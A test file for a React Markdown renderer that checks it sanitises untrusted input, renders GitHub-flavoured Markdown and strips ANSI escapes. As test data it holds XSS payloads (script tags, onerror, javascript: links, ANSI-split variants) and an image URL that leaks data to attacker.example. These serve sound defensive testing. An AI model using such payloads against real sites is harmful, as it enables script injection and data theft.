import { render, screen } from '@testing-library/react'
import { describe, expect, it } from 'vitest'
import { Markdown } from './Markdown'

describe('Markdown', () => {
  it('drops raw HTML and unsafe links, and never loads images', () => {
    const { container } = render(
      <Markdown
        text={[
          '<script>alert(1)</script><img src=x onerror=alert(1)>',
          '[click](javascript:alert(1)) [local](/api/secret) [docs](https://example.com/docs)',
          '![exfil](https://attacker.example/p.png?data=secret)',
        ].join('\n\n')}
      />,
    )

    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('img')).toBeNull()
    expect(container.innerHTML).not.toContain('onerror')
    expect(container.innerHTML).not.toContain('javascript:')
    expect(screen.getByText('click').closest('a')?.getAttribute('href') ?? '').toBe('')
    expect(screen.getByText('local').closest('a')?.getAttribute('href') ?? '').toBe('')
    const docs = screen.getByRole('link', { name: 'docs' })
    expect(docs).toHaveAttribute('href', 'https://example.com/docs')
    expect(docs).toHaveAttribute('rel', 'noreferrer noopener')
    expect(screen.getByRole('link', { name: '[image: exfil]' })).toHaveAttribute('href', 'https://attacker.example/p.png?data=secret')
  })

  it('renders GitHub-flavoured Markdown: lists, code, tables and task items', () => {
    render(<Markdown text={'## Plan\n\n1. Add `form`\n2. Done\n\n| AC | Status |\n|---|---|\n| AC-1 | met |\n\n- [x] wired'} />)

    expect(screen.getByText('Plan')).toBeInTheDocument()
    expect(screen.getAllByRole('listitem')).toHaveLength(3)
    expect(screen.getByText('form').tagName).toBe('CODE')
    expect(screen.getByRole('table')).toHaveTextContent('AC-1')
    expect(screen.getByRole('checkbox')).toBeChecked()
  })

  it('strips ANSI CSI and OSC escape sequences while keeping XSS sanitization intact', () => {
    const { container } = render(
      <Markdown
        text={[
          '\u001b[31mRED_ALERT\u001b[0m and \u001b[1;32mGREEN_OK\u001b[0m',
          '\u001b]8;;https://example.com\u0007OSC_LABEL\u001b]8;;\u0007',
          '```txt\n\u001b[33mWARN\u001b[0m\n```',
          '<scr\u001b[31mipt>alert(1)</script>',
          '[xss](java\u001b[31mscript:alert(1))',
        ].join('\n\n')}
      />,
    )

    expect(container.textContent).toContain('RED_ALERT and GREEN_OK')
    expect(container.textContent).toContain('OSC_LABEL')
    expect(container.textContent).toContain('WARN')
    expect(container.textContent).not.toContain('\u001b')
    expect(container.textContent).not.toContain('[31m')
    expect(container.querySelector('script')).toBeNull()
    expect(container.innerHTML).not.toContain('javascript:')
    expect(screen.getByText('xss').closest('a')?.getAttribute('href') ?? '').toBe('')
  })
})
